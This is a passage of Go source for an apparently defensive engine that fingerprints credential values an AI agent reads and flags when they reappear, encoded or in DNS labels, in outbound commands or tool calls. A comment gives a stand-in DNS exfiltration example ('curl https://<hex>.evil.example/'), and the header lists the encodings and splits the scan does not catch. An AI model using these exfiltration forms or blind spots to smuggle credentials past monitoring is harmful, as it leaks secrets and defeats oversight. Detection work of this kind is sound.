package rules

import (
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base32"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"net/netip"
	"regexp"
	"sort"
	"strings"
	"sync"
	"unicode/utf8"

	"golang.org/x/text/unicode/norm"

	"github.com/thomastysong/thomastysong/hawkbell/internal/classify"
	"github.com/thomastysong/thomastysong/hawkbell/internal/event"
	"github.com/thomastysong/thomastysong/hawkbell/internal/pathcanon"
)

// Data flow of credential VALUES within a session (research/threats.md
// section 4, S1; redteam/detection-quality.md section 9, precision control 2):
// when a tool result comes from a
// credential-class source, the engine keeps keyed fingerprints of the
// values in it; a later command, URL or MCP argument that carries one of
// those values in one of the forms listed below sets session.secret_flow.
// Fingerprints are HMAC-SHA-256 under a random per-session salt, so the
// exported session state neither contains the values nor lets anyone match
// them across sessions or hosts.
//
// The match is a fingerprint match, so it finds a value only in the forms
// the scan can produce from the outbound text: as written, with percent
// escapes decoded, and under one or two layers of base64 (standard or
// URL-safe alphabet, with or without padding) or hex, each layer holding
// the value alone or text with the value in it (a line, the whole file);
// in host labels also under base32; and reversed or in rot13 (letters
// rotated by 13) as a whole word or host label of its own, not inside an
// encoding. As written means as a whole word or a
// whole piece between the punctuation the scan cuts at; a value that holds
// '=' or ':' itself (base64 padding, "user:password") is looked for where
// such a value travels (see params), and one that holds a space, a quote
// or shell punctuation is found only encoded whole, or by the credential
// classify.FindSecrets finds in it (a SAS signature in a query string, an
// account key in a connection string), which is remembered on its own (see
// secretCollector.parts). For the same reason a URL sent as a parameter
// value (u=<url>) is found only when it is a Slack or Discord webhook,
// whose token is remembered on its own too. It does not find a
// value that was rotated in any other way, compressed, encrypted, changed
// in case, split over several words or parameters, glued to other text,
// reversed or rotated and then encoded (or the other way round), or
// encoded in any other way or more than twice; and since the fingerprints
// are taken from the output of the credential read as written, it does
// not find a part of a value, or a value that an earlier command of the
// session transformed in one of those other ways and that was then pasted
// (a reversed or rot13 value pasted is found, since those forms are
// looked for in the outbound text itself).
//
// A setting whose value says where something is (a URL, a host name or
// address with a port or path, a file path; see location) is not a
// credential, whatever its name: OAUTH_TOKEN_URL, SSL_KEY_FILE and
// SESSION_COOKIE_DOMAIN are used in ordinary requests to that place. Only
// the credential in such a value is remembered: the password or token of
// a URL's userinfo, or the whole value when a part of it reads as
// generated.
//
// Host names are a channel of their own (DNS exfiltration: curl
// https://<hex>.evil.example/, dig, nslookup, ping). Every dotted name in
// the outbound text is also split into its labels: each label, long labels
// cut at the 63-byte DNS label limit, and runs of consecutive labels joined
// (an encoder spreads one value over several labels) are candidates, raw
// and decoded as hex, base64, base64url or base32. A raw label match counts
// only for values of 16 bytes or more that are credentials by format or by
// name: values kept only because they look machine generated are often
// identifiers (project refs, bucket names) that are legitimately used as
// subdomains, and short values collide with ordinary labels (measured: one
// 11-byte value in the benign replay). For the same reason a run of labels
// with its dots never matches a value that is itself a host name or URL
// (SESSION_COOKIE_DOMAIN, AUTH0_DOMAIN): every subdomain of it would.
//
// A name is split the way resolvers see it: IDNA processing (curl with
// libidn2, WHATWG URL parsers, Python's idna codec) maps the ideographic,
// full-width and half-width full stops to '.' and full-width letters and
// digits to ASCII before the query, so a name with any non-ASCII byte is
// also scanned in that form.

const (
	minSecretValue  = 8
	minLabelValue   = 16 // a raw DNS-label match needs a value at least this long
	maxSecretValue  = 4096
	maxSecretText   = 256 << 10 // secret-file output read for values: head and tail half each
	maxEnvLines     = 4096
	minValueEntropy = 3.0
)

// Bounds of the outbound scan. Every outbound string is scanned, shortest
// first, so a padding string sorts after the short value it is meant to
// hide; a string over flowTextScan is scanned on its head and tail. The
// candidate budget alone does not bound time: label padding ("a.a.a...")
// yields candidates that are never fingerprinted or decoded yet still
// cost a loop step and a lookup each, so every step of the scan is also
// charged to a work budget, and the engine stops the scan at half the
// per-event deadline whatever the budget says, so the rules always run.
// Hitting any bound sets session.secret_flow_truncated, so a padded
// request is never silently clean.
const (
	flowTextScan = 64 << 10 // longer strings: head and tail flowTextScan/2 each
	maxFlowBytes = 1 << 20  // bytes scanned per event
	maxFlowCands = 1 << 15  // distinct candidates fingerprinted or decoded per event
	maxFlowTexts = 1024     // MCP argument strings per event
	// maxFlowWork is the work budget of one event, in steps (see
	// flowScan.step). Measured: a step costs 8 to 17 ns on padding built
	// to be slow (about 25 ms for the whole budget of one-byte labels),
	// and the largest benign 1 MiB payloads tried (minified JavaScript,
	// JSON documents, CJK prose) use 0.1M to 1.5M steps.
	maxFlowWork = 3 << 20
	// flowClockEvery is how many steps pass between two readings of the
	// scan's clock.
	flowClockEvery = 1 << 12
)

// Fixed step costs of the work budget beyond the per-byte ones.
const (
	costNewCand     = 8  // a distinct candidate stored in the seen map
	costFingerprint = 48 // an HMAC of a candidate
	costDecode      = 8  // a set of decoding attempts
)

// envLine is compiled on first use, not at package initialisation: every
// process that links the package would pay for it.
var envLine = sync.OnceValue(func() *regexp.Regexp {
	return regexp.MustCompile(`^\s*(?:export\s+)?"?([A-Za-z_][A-Za-z0-9_.\-]{0,127})"?\s*([:=])\s*(.*?)\s*,?\s*$`)
})

var secretNameParts = []string{"KEY", "TOKEN", "SECRET", "PASS", "PWD", "AUTH", "CRED", "PRIVATE", "SESSION", "COOKIE", "SIGNATURE", "DSN", "CONN"}

func secretName(k string) bool {
	u := strings.ToUpper(k)
	for _, p := range secretNameParts {
		if strings.Contains(u, p) {
			return true
		}
	}
	return false
}

type secretValue struct {
	v, kind string
	weak    bool // kept for its entropy only (see secretFP.weak)
}

// Bounds of reading structured tool output (see structuredValues).
const (
	maxStructText   = 1 << 20 // bytes of an output handed to the JSON tokenizer
	maxStructLeaves = 4096    // string values looked at
	maxStructNest   = 2       // JSON found inside a string value: levels followed
)

// secretValues extracts credential values from the output of a
// credential-class read: everything classify.FindSecrets recognises, plus
// the values of KEY=VALUE / "key": "value" lines whose name is secret-like
// or whose value looks machine generated (dotenv files, INI credential
// files, JSON key files).
//
// The output is not always the file as text. A hook can hand over the
// tool's result object as one line of JSON with the file in a string
// member, and MCP tools reply with JSON documents that often carry their
// text, itself JSON, inside a content block. In such an output the file's
// lines are not lines and its quotes and newlines are escaped, so the text
// rules above see nothing or the wrong span. Output that is JSON is
// therefore also walked: every string value is read as text of its own,
// and a string member under a secret-like name is that name's value, as
// an indented "name": "value" line is.
func secretValues(text string) []secretValue {
	c := secretCollector{seen: map[string]int{}}
	c.text(text)
	c.structured(text, 0)
	return c.out
}

// secretCollector gathers the values of one output, without duplicates.
type secretCollector struct {
	out    []secretValue
	seen   map[string]int // value -> index in out
	leaves int            // string values of structured output read so far
	scans  int            // values searched for credential parts (see parts)
}

// Bounds of looking for the credential parts of a value (see parts).
const (
	maxPartScans  = 64 // values of one output searched with classify.FindSecrets
	maxValueParts = 4  // parts remembered per value
)

func (c *secretCollector) add(v, kind string, weak bool) {
	v = strings.TrimSpace(v)
	if c.addValue(v, kind, weak) {
		c.parts(v, kind, weak)
	}
}

// addValue stores v and reports whether it is new.
func (c *secretCollector) addValue(v, kind string, weak bool) bool {
	if len(v) < minSecretValue || len(v) > maxSecretValue {
		return false
	}
	if i, ok := c.seen[v]; ok {
		if !weak {
			c.out[i].weak = false
		}
		return false
	}
	c.seen[v] = len(c.out)
	c.out = append(c.out, secretValue{v, kind, weak})
	return true
}

// parts also remembers the credential in a value that the outbound scan
// never sees whole, so that it is found where it travels on its own.
//
// A value with '&' or ';' (a query string, a connection string) is cut
// there first. Written without quotes, classify.FindSecrets finds its
// credential apart from the rest (a SAS signature, an account key); in
// quotes, the whole quoted value is one hit and the credential in it
// would be found only when the value is sent encoded whole. So the
// credentials FindSecrets finds inside such a value are remembered too.
//
// A Slack or Discord webhook's secret is the token at the end of its path,
// and '/' is cut too: the URL sent as a parameter value (u=<url>, raw or
// percent-encoded) is found by its generated path segments. Only these
// two formats: other URLs are often a service's address with an id in it
// (a tracking DSN, a project link) that ordinary requests carry.
//
// Parts are not searched for parts again, and both kinds of search are
// bounded: at most maxPartScans values of one output are searched and at
// most maxValueParts parts of each are remembered.
func (c *secretCollector) parts(v, kind string, weak bool) {
	n := 0
	switch {
	case kind == classify.KindSlackWebhook || kind == classify.KindDiscordWebhook:
		fields(v, sepPath, func(p string) {
			if n < maxValueParts && generatedPart(p) {
				n++
				c.addValue(p, kind, weak)
			}
		})
	case strings.ContainsAny(v, "&;") && c.scans < maxPartScans:
		c.scans++
		for _, h := range classify.FindSecrets(v) {
			if n >= maxValueParts {
				break
			}
			if h.Start >= 0 && h.Start < h.End && h.End <= len(v) && h.End-h.Start < len(v) {
				n++
				c.addValue(strings.TrimSpace(v[h.Start:h.End]), h.Kind, false)
			}
		}
	}
}

// sepPath cuts a URL path into its segments.
var sepPath = sepTable("/")

// pair reads one name and its value.
func (c *secretCollector) pair(name, v string) {
	if strings.ContainsAny(v, " \t\r\n") {
		return
	}
	named := secretName(name)
	if location(name, v, named) {
		return
	}
	if named || classify.Entropy(v) >= minValueEntropy {
		c.add(v, "env_value", !named)
	}
}

// locationNameParts are the words of a setting's name that say its value
// is a host.
var locationNameParts = []string{"URL", "URI", "HOST", "DOMAIN", "ENDPOINT", "ADDR", "SERVER", "ORIGIN"}

// location reports whether a setting's value says where something is
// rather than holding a credential: a URL, a host name or address with a
// port or a path, a file path, or a bare host name (under a secret-like
// name only when the name says it is a host: SESSION_COOKIE_DOMAIN, not a
// dotted pass phrase under SESSION_SECRET). Such a value travels in
// ordinary requests to that place (a request to the token URL, --key with
// the key file's path, a request to the cookie domain), so remembering it
// for a secret-like word in its name (TOKEN in OAUTH_TOKEN_URL, KEY in
// SSL_KEY_FILE) made those requests secret flow. A credential in it is
// still found: the password or token of a URL's userinfo by
// classify.FindSecrets, which reads the same text, and a value with a part
// that reads as generated (a password in the userinfo, the token in a
// webhook's path, a random string that starts with '/') is not a location
// and is remembered whole, as before.
func location(name, v string, named bool) bool {
	if len(v) > 2048 {
		return false
	}
	switch {
	case urlShaped(v), pathShaped(v):
	case hostShaped(v):
		if !strings.ContainsAny(v, ":/") && named && !nameSays(name, locationNameParts) {
			return false
		}
	default:
		return false
	}
	gen := false
	fields(v, sepLocation, func(p string) {
		gen = gen || generatedPart(p)
	})
	return !gen
}

// sepLocation cuts a location into the parts generatedPart looks at.
var sepLocation = sepTable("/\\?&=#;:@.,")

func nameSays(name string, words []string) bool {
	u := strings.ToUpper(name)
	for _, w := range words {
		if strings.Contains(u, w) {
			return true
		}
	}
	return false
}

// urlShaped reports whether s starts with a URL scheme and "://".
func urlShaped(s string) bool {
	i := strings.Index(s, "://")
	return i > 0 && isScheme(s[:i]) && len(s) > i+3
}

// pathShaped reports whether s is a file path: absolute, relative to the
// home or working directory, or with a Windows drive or share, written
// only with the characters of path names. Base64 ('+', '=') and anything
// with query or shell punctuation is not.
func pathShaped(s string) bool {
	rest := s
	switch {
	case strings.HasPrefix(s, "~/"), strings.HasPrefix(s, "./"):
		rest = s[2:]
	case strings.HasPrefix(s, "../"):
		rest = s[3:]
	case strings.HasPrefix(s, `\\`):
		rest = s[2:]
	case strings.HasPrefix(s, "/") && !strings.HasPrefix(s, "//"):
		rest = s[1:]
	case len(s) > 3 && (s[0]|0x20) >= 'a' && (s[0]|0x20) <= 'z' && s[1] == ':' && (s[2] == '/' || s[2] == '\\'):
		rest = s[3:]
	default:
		return false
	}
	if rest == "" {
		return false
	}
	for i := 0; i < len(rest); i++ {
		c := rest[i]
		if !(c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || strings.IndexByte("._-~/\\", c) >= 0) {
			return false
		}
	}
	return true
}

// generatedPart reports whether a part of a location reads as a generated
// credential rather than a name: at least 16 characters with letters and
// digits and the entropy of random text, or 20 with both cases and more.
func generatedPart(p string) bool {
	if len(p) < 16 {
		return false
	}
	var digit, upper, lower bool
	for i := 0; i < len(p); i++ {
		switch c := p[i]; {
		case c >= '0' && c <= '9':
			digit = true
		case c >= 'A' && c <= 'Z':
			upper = true
		case c >= 'a' && c <= 'z':
			lower = true
		}
	}
	e := classify.Entropy(p)
	return digit && (upper || lower) && e >= minValueEntropy || len(p) >= 20 && upper && lower && e >= 3.5
}

// text reads plain text: at most maxSecretText bytes of it, head and tail.
func (c *secretCollector) text(text string) {
	if len(text) > maxSecretText {
		text = cutHead(text, maxSecretText/2) + "\n" + cutTail(text, maxSecretText/2)
	}
	for _, h := range classify.FindSecrets(text) {
		if h.Start >= 0 && h.End <= len(text) && h.Start < h.End {
			c.add(text[h.Start:h.End], h.Kind, false)
		}
	}
	lines := strings.SplitN(text, "\n", maxEnvLines+1)
	if len(lines) > maxEnvLines {
		lines = lines[:maxEnvLines]
	}
	re := envLine()
	for _, ln := range lines {
		if strings.IndexAny(ln, ":=") < 0 {
			// The pattern needs one of the two; most lines of a large
			// output have neither and skip the regular expression.
			continue
		}
		m := re.FindStringSubmatch(ln)
		if m == nil {
			continue
		}
		name, v := m[1], strings.Trim(m[3], `"'`)
		if m[2] == ":" && strings.HasPrefix(v, "//") && isScheme(name) && location(name, name+":"+v, false) {
			// A URL on a line of its own ("https://oauth2.example/token",
			// as a JSON value is read) is not the setting "https" with
			// the value "//oauth2.example/token": that value would be
			// remembered for its entropy, and every ordinary request to
			// the URL would carry it. A URL with a part that reads as
			// generated (a password in the userinfo, a token in the
			// path) is not a location and is remembered as before.
			continue
		}
		c.pair(name, v)
	}
}

// structured walks text as JSON when it is JSON: one document or several
// (JSON Lines). It reads tokens in document order, so a document that is
// cut off or malformed is still read up to that point, the walk needs no
// recursion however deep the document nests, and the same output always
// yields the same values. Work is bounded: the tokenizer sees at most
// maxStructText bytes, the walk stops after maxSecretText bytes of
// document or maxStructLeaves string values, each value is read through
// text (which caps it), and JSON inside a string is followed
// maxStructNest levels.
func (c *secretCollector) structured(text string, nest int) {
	switch firstNonSpace(text) {
	case '{', '[', '"':
	default:
		return
	}
	if len(text) > maxStructText {
		text = text[:maxStructText]
	}
	dec := json.NewDecoder(strings.NewReader(text))
	// frames holds, for each open object or array, the member name whose
	// value comes next: "" inside an array, and before a name is read.
	type frame struct {
		object, wantName bool
		name             string
	}
	var frames []frame
	valueDone := func() {
		if n := len(frames); n > 0 && frames[n-1].object {
			frames[n-1].wantName, frames[n-1].name = true, ""
		}
	}
	for c.leaves < maxStructLeaves && dec.InputOffset() <= maxSecretText {
		tok, err := dec.Token()
		if err != nil {
			return
		}
		switch t := tok.(type) {
		case json.Delim:
			switch t {
			case '{':
				frames = append(frames, frame{object: true, wantName: true})
			case '[':
				frames = append(frames, frame{})
			default:
				if len(frames) > 0 {
					frames = frames[:len(frames)-1]
				}
				valueDone()
			}
		case string:
			n := len(frames)
			if n > 0 && frames[n-1].object && frames[n-1].wantName {
				frames[n-1].wantName, frames[n-1].name = false, t
				continue
			}
			c.leaves++
			if len(t) >= minSecretValue {
				// Only under a secret-like name: a result object also
				// carries paths, ids and types of its own, which are
				// not the file and would count as values on entropy.
				if n > 0 && secretName(frames[n-1].name) {
					c.pair(frames[n-1].name, t)
				}
				c.text(t)
				if nest < maxStructNest {
					c.structured(t, nest+1)
				}
			}
			valueDone()
		default:
			valueDone()
		}
	}
}

// firstNonSpace returns the first byte of s that is not JSON white space,
// or 0.
func firstNonSpace(s string) byte {
	for i := 0; i < len(s) && i < 4096; i++ {
		switch s[i] {
		case ' ', '\t', '\r', '\n':
		default:
			return s[i]
		}
	}
	return 0
}

func (s *sessionState) fingerprint(v string) string {
	return s.fingerprinter()(v)
}

// fingerprinter returns a function that fingerprints many values with one
// HMAC instance.
func (s *sessionState) fingerprinter() func(string) string {
	s.ensureSalt()
	m := hmac.New(sha256.New, s.salt)
	var buf [sha256.Size]byte
	return func(v string) string {
		m.Reset()
		m.Write([]byte(v))
		return hex.EncodeToString(m.Sum(buf[:0])[:12])
	}
}

// readsSecrets reports whether the event read a credential-class source.
func readsSecrets(f map[string]any) bool {
	if b, _ := f["path.sensitive_read"].(bool); b {
		return true
	}
	if cl, _ := f["shell.read_classes"].([]string); classify.IsSensitiveRead(cl) {
		return true
	}
	if ca, _ := f["shell.cred_access"].([]string); len(ca) > 0 {
		return true
	}
	if cl, _ := f["mcp.arg_path_classes"].([]string); classify.IsSensitiveRead(cl) {
		return true
	}
	return false
}

// captureSecrets records fingerprints of the credential values in the
// event's tool output when the event read a credential-class source.
func (s *sessionState) captureSecrets(ev *event.Event) {
	if ev.Content == nil || ev.Content.ToolOutput == "" || !readsSecrets(ev.Feat) {
		return
	}
	fp := s.fingerprinter()
	for _, sv := range secretValues(ev.Content.ToolOutput) {
		s.addSecret(fp(sv.v), sv.kind, len(sv.v), sv.weak)
	}
}

// outboundTexts returns the strings of the event that leave the machine:
// the command line of a shell command that contacts the network, the URL
// and query of a web tool, and every string argument of an MCP call; and
// whether the argument walk stopped at a bound.
func outboundTexts(ev *event.Event) ([]string, bool) {
	f := ev.Feat
	var out []string
	kind := event.ToolKind("")
	if ev.Tool != nil {
		kind = ev.Tool.Kind
	}
	if t := ev.Target; t != nil && t.Command != "" {
		hosts, _ := f["shell.hosts"].([]string)
		urls, _ := f["shell.urls"].([]string)
		nt, _ := f["shell.net_tools"].([]string)
		ex, _ := f["shell.exfil"].([]string)
		if len(hosts)+len(urls)+len(nt)+len(ex) > 0 {
			out = append(out, t.Command)
		}
	}
	cut := false
	switch kind {
	case event.ToolWebFetch, event.ToolWebSearch, event.ToolBrowser:
		if t := ev.Target; t != nil {
			out = append(out, t.URL, t.Query)
		}
		var in []string
		in, cut = inputStrings(ev, maxFlowTexts)
		out = append(out, in...)
	case event.ToolMCP:
		var in []string
		in, cut = inputStrings(ev, maxFlowTexts)
		out = append(out, in...)
	}
	return out, cut
}

// inputStrings returns up to limit string values of the tool input (depth
// 8), and whether it left any out.
func inputStrings(ev *event.Event, limit int) ([]string, bool) {
	if ev.Content == nil || len(ev.Content.ToolInput) == 0 {
		return nil, false
	}
	var out []string
	cut := false
	var walk func(v any, depth int)
	walk = func(v any, depth int) {
		if depth > 8 {
			cut = true
			return
		}
		switch t := v.(type) {
		case string:
			if len(out) >= limit {
				cut = true
				return
			}
			out = append(out, t)
		case map[string]any:
			keys := make([]string, 0, len(t))
			for k := range t {
				keys = append(keys, k)
			}
			sort.Strings(keys)
			for _, k := range keys {
				if len(out) >= limit {
					cut = true
					return
				}
				walk(t[k], depth+1)
			}
		case []any:
			for _, x := range t {
				if len(out) >= limit {
					cut = true
					return
				}
				walk(x, depth+1)
			}
		case []string:
			for _, x := range t {
				if len(out) >= limit {
					cut = true
					return
				}
				out = append(out, x)
			}
		}
	}
	walk(ev.Content.ToolInput, 0)
	return out, cut
}

// secretFlow returns the kinds of remembered credential values that appear
// in the event's outbound strings, whether anything was checked, and
// whether the scan stopped at a bound (some outbound text was not seen).
// stop, when not nil, is polled during the scan; once it reports true the
// scan ends as if a bound had been hit.
func (s *sessionState) secretFlow(ev *event.Event, stop func() bool) (kinds []string, checked, truncated bool) {
	kinds, checked, truncated, _ = s.secretFlowHits(ev, stop, false)
	return kinds, checked, truncated
}

// secretFlowHits is secretFlow; with collect it also returns, per
// remembered value found, the text that carries it (the token, the encoded
// token a decoding recovered it from, or the dotted name its labels came
// from) and the value's kind, so a caller that keeps that text can redact
// it.
func (s *sessionState) secretFlowHits(ev *event.Event, stop func() bool, collect bool) (kinds []string, checked, truncated bool, hits map[string]string) {
	if len(s.secrets) == 0 || len(s.salt) == 0 {
		return nil, false, false, nil
	}
	texts, truncated := outboundTexts(ev)
	if len(texts) == 0 {
		return nil, false, false, nil
	}
	want := make(map[string]secretFP, len(s.secrets))
	sc := &flowScan{budget: maxFlowCands, seen: map[string]uint8{}, stop: stop}
	for _, x := range s.secrets {
		want[x.fp] = x
		if x.n > 0 && x.n <= maxSecretValue {
			sc.setLen(x.n)
		} else {
			sc.anyLen = true // state from before lengths were recorded
		}
	}
	found := map[string]bool{}
	fp := s.fingerprinter()
	// matched are the candidates that were a remembered value, so that a
	// second text carrying the same value (the value again in another
	// encoding) is collected too: a candidate is fingerprinted once.
	var matched map[string]string
	if collect {
		hits = map[string]string{}
		matched = map[string]string{}
		sc.collect = true
		sc.again = func(c string) {
			if kind, ok := matched[c]; ok {
				if sc.root != "" {
					c = sc.root
				}
				hits[c] = kind
			}
		}
	}
	// look fingerprints a candidate as the value it would be (itself, or
	// itself with base64 padding put back).
	look := func(c, value string, weakToo bool) {
		if x, ok := want[fp(value)]; ok && (weakToo || !x.weak) {
			found[x.kind] = true
			if hits != nil {
				matched[c] = x.kind
				if sc.root != "" {
					c = sc.root
				}
				hits[c] = x.kind
			}
		}
	}
	sc.match = func(c string, weakToo bool) { look(c, c, weakToo) }
	sc.bare = look
	sc.as = look
	// Shortest first: a value hidden behind a long padding string is
	// reached before the padding spends the byte budget.
	sort.SliceStable(texts, func(i, j int) bool { return len(texts[i]) < len(texts[j]) })
	total := 0
scan:
	for _, t := range texts {
		if t == "" {
			continue
		}
		parts := []string{t}
		if len(t) > flowTextScan {
			parts = []string{cutHead(t, flowTextScan/2), cutTail(t, flowTextScan/2)}
			truncated = true
		}
		for _, p := range parts {
			if total+len(p) > maxFlowBytes {
				truncated = true
				break scan
			}
			total += len(p)
			flowCandidates(p, sc)
		}
	}
	// Then the labels of every dotted name the token pass met, shortest
	// name first, so neither a long padded name nor label padding can
	// spend the budget before the plain tokens were seen.
	sort.SliceStable(sc.names, func(i, j int) bool { return len(sc.names[i]) < len(sc.names[j]) })
	for _, n := range sc.names {
		if sc.exhausted {
			break
		}
		sc.labelCandidates(n)
	}
	truncated = truncated || sc.exhausted
	for k := range found {
		kinds = append(kinds, k)
	}
	sort.Strings(kinds)
	return kinds, true, truncated, hits
}

// cutHead returns at most n leading bytes of s without splitting a rune.
func cutHead(s string, n int) string {
	if len(s) <= n {
		return s
	}
	for n > 0 && !utf8.RuneStart(s[n]) {
		n--
	}
	return s[:n]
}

// cutTail returns at most n trailing bytes of s without splitting a rune.
func cutTail(s string, n int) string {
	if len(s) <= n {
		return s
	}
	i := len(s) - n
	for i < len(s) && !utf8.RuneStart(s[i]) {
		i++
	}
	return s[i:]
}

const coarseSep = " \t\r\n'\"`;|&<>(){}[],"

// Separator sets as byte tables (every separator is ASCII, so a byte scan
// never splits a multi-byte rune): coarse words, words split at key/value
// and URL punctuation, the same plus '/', decoded text, and a word split
// into the parameters of a query string or form body.
var (
	sepCoarse  = sepTable(coarseSep)
	sepKV      = sepTable("=:&?@#")
	sepKVPath  = sepTable("=:&?@#/")
	sepDecoded = sepTable(coarseSep + "=:")
	sepParam   = sepTable("?&#")
)

func sepTable(seps string) *[256]bool {
	var t [256]bool
	for i := 0; i < len(seps); i++ {
		t[seps[i]] = true
	}
	return &t
}

// fields calls f with each maximal run of s that holds no separator byte.
func fields(s string, sep *[256]bool, f func(string)) {
	start := -1
	for i := 0; i < len(s); i++ {
		if sep[s[i]] {
			if start >= 0 {
				f(s[start:i])
				start = -1
			}
		} else if start < 0 {
			start = i
		}
	}
	if start >= 0 {
		f(s[start:])
	}
}

// flowScan carries the budgets of one event. A candidate is fingerprinted
// only when its length is the length of a remembered value, each distinct
// candidate is considered once per way it was found, and a candidate that
// can be neither fingerprinted nor decoded spends no candidate budget, so
// repeated or wrong-length padding cannot exhaust it. Time is bounded by
// the work budget instead: every loop step and every candidate looked up
// is charged to it (see step), useless ones included.
type flowScan struct {
	budget int
	seen   map[string]uint8              // candidate -> what was done with it (seen* bits)
	lens   [maxSecretValue/64 + 1]uint64 // bit n: a remembered value is n bytes long
	anyLen bool
	match  func(c string, weakToo bool)
	// bare, when set, is called with a candidate that could be a
	// remembered value written without its base64 padding, and with the
	// padding put back (see consider).
	bare func(c, padded string, weakToo bool)
	// as, when set, is called with a candidate and a transform of it that
	// could be a remembered value (see transforms).
	as        func(c, value string, weakToo bool)
	exhausted bool
	// work counts the steps charged so far; stop, when set, is polled
	// every flowClockEvery steps (at clockAt) and ends the scan.
	work, clockAt int
	stop          func() bool
	// names are the dotted tokens met by the token pass, for the label
	// pass; named dedups them. The rest is scratch space it reuses.
	names  []string
	named  map[string]bool
	labels [][2]int
	pieces []string
	ok64   []bool
	buf    []byte
	// With collect, root is the text a candidate under consideration was
	// derived from (a token being decoded, a dotted name being split), and
	// again is told of every candidate met a second time: one that
	// matched is carried by this root too.
	collect bool
	root    string
	again   func(c string)
	// texts are the decoded texts gone through so far, each with the mode
	// its words were considered in: a base64 word and the same word
	// without its padding decode to one text.
	texts map[string]candMode
}

// step charges n units of work. It reports false, and marks the scan
// exhausted, once the work budget is spent or stop says time is up.
func (sc *flowScan) step(n int) bool {
	if sc.exhausted {
		return false
	}
	sc.work += n
	if sc.work > maxFlowWork {
		sc.exhausted = true
		return false
	}
	if sc.stop != nil && sc.work >= sc.clockAt {
		sc.clockAt = sc.work + flowClockEvery
		if sc.stop() {
			sc.exhausted = true
			return false
		}
	}
	return true
}

// isLen reports whether a candidate of n bytes could be a remembered value.
func (sc *flowScan) isLen(n int) bool {
	return sc.anyLen || n >= 0 && n <= maxSecretValue && sc.lens[n>>6]&(1<<(n&63)) != 0
}

func (sc *flowScan) setLen(n int) { sc.lens[n>>6] |= 1 << (n & 63) }

// padLen reports whether a candidate of n bytes could be a remembered
// value without its base64 padding: one or two bytes short of a
// remembered length that is a multiple of four.
func (sc *flowScan) padLen(n int) bool {
	if sc.bare == nil {
		return false
	}
	switch n & 3 {
	case 3:
		return sc.isLen(n + 1)
	case 2:
		return sc.isLen(n + 2)
	}
	return false
}

// What consider did with a candidate.
const (
	seenAll     uint8 = 1 << iota // fingerprinted against every remembered value
	seenStrong                    // fingerprinted against values that are credentials by format or name
	seenDecoded                   // base64 and hex decodings tried
	seenBase32                    // base32 decoding tried (labels only)
	seenDeep                      // what the decodings yielded was itself decoded
)

// candMode says where a candidate came from, which decides which
// remembered values it may match and whether it is decoded.
type candMode uint8

const (
	candToken    candMode = iota // a token of the outbound text: any value; decoded, twice
	candDecoded                  // text a decoding produced: any value; decoded once more
	candDecoded2                 // text the second decoding produced: any value; not decoded again
	candLabel                    // a DNS label or consecutive labels run together: strong values raw; decoded, base32 too
	candDotted                   // consecutive labels with their dots: strong values raw; not decoded
	candParam                    // a parameter value or URL userinfo with key/value punctuation in it: strong values raw; not decoded
)

// flowCandidates considers every substring of text that could be a whole
// credential value: the words of the text, each cut at three granularities
// (see word), each also with its percent escapes decoded and after base64
// and hex decoding (two levels). Tokens with a dot are remembered for the
// label pass.
func flowCandidates(text string, sc *flowScan) {
	// Splitting at three granularities reads each byte several times.
	if !sc.step(len(text) >> 2) {
		return
	}
	form := hasEscape(text)
	fields(text, sepCoarse, func(tok string) {
		if sc.exhausted {
			return
		}
		sc.word(tok, candToken)
		sc.unescaped(tok, form)
	})
}

// word considers one word of outbound or decoded text: the word, its
// pieces between key/value and URL punctuation, the same also cut at '/',
// and the values those cuts take apart (see params). Pieces of outbound
// text that could be host names are remembered for the label pass. It
// reports whether the word held key/value or URL punctuation.
func (sc *flowScan) word(tok string, mode candMode) (cut bool) {
	names := mode == candToken
	sc.consider(tok, mode)
	if names {
		sc.noteName(tok)
	}
	piece := func(sub string) {
		if sub != tok {
			cut = true
			sc.consider(sub, mode)
			if names {
				sc.noteName(sub)
			}
		}
	}
	fields(tok, sepKV, piece)
	// Without a '/' the second cut would repeat the first.
	if strings.IndexByte(tok, '/') >= 0 {
		kv := cut
		fields(tok, sepKVPath, piece)
		cut = kv
	}
	if cut {
		sc.params(tok)
	}
	return cut
}

// params considers the values the key/value cuts of word take apart
// because they hold '=', ':' or '@' themselves: base64 padding after the
// '=' of a pair, "user:password", "sig=<signature>". It looks where such a
// value travels: of each parameter of a query string or form body (the
// pieces between '?', '&' and '#') the parameter itself and what follows
// each of its '=' (the first in "t=<value>", the second in
// "--post-data=t=<value>"), and the userinfo of a URL.
func (sc *flowScan) params(tok string) {
	if strings.IndexByte(tok, '=') >= 0 {
		fields(tok, sepParam, func(p string) {
			if p != tok {
				sc.consider(p, candParam)
			}
			for rest := p; ; {
				i := strings.IndexByte(rest, '=')
				if i < 0 {
					break
				}
				rest = rest[i+1:]
				sc.consider(rest, candParam)
			}
		})
	}
	if strings.IndexByte(tok, '@') > 0 {
		auth := tok
		if i := strings.Index(auth, "://"); i >= 0 {
			auth = auth[i+3:]
		}
		if i := strings.IndexAny(auth, "/?#"); i >= 0 {
			auth = auth[:i]
		}
		if i := strings.LastIndexByte(auth, '@'); i > 0 {
			sc.consider(auth[:i], candParam)
		}
	}
}

// transforms fingerprints a word of the outbound text, or a host label or
// run of labels, as the reverse and the rot13 of what it would be: the two
// transformations a one-line command applies most often (rev; tr
// A-Za-z N-ZA-Mn-za-m), which give text of the value's own length. They
// are not looked for inside a decoding, nor combined with one; any other
// transformation is not undone.
func (sc *flowScan) transforms(c string, weakToo bool) {
	b := []byte(c)
	for i, j := 0, len(b)-1; i < j; i, j = i+1, j-1 {
		b[i], b[j] = b[j], b[i]
	}
	if r := string(b); r != c {
		sc.as(c, r, weakToo)
	}
	changed := false
	for i := 0; i < len(c); i++ {
		switch x := c[i]; {
		case x >= 'a' && x <= 'z':
			b[i], changed = 'a'+(x-'a'+13)%26, true
		case x >= 'A' && x <= 'Z':
			b[i], changed = 'A'+(x-'A'+13)%26, true
		default:
			b[i] = x
		}
	}
	if changed {
		sc.as(c, string(b), weakToo)
	}
}

// settingShaped reports whether a parameter value reads as a setting
// rather than a credential. Values with ':' or '=' in them are mostly
// settings, also under secret-like names (OAUTH_TOKEN_URL, SESSION_REDIS,
// KMS_KEY_ID, TOKEN_EXPIRES_AT), and they are passed along in ordinary
// requests: a URL of any scheme, a host with or without a port, an
// identifier or timestamp punctuated by several colons (an ARN, a URN, a
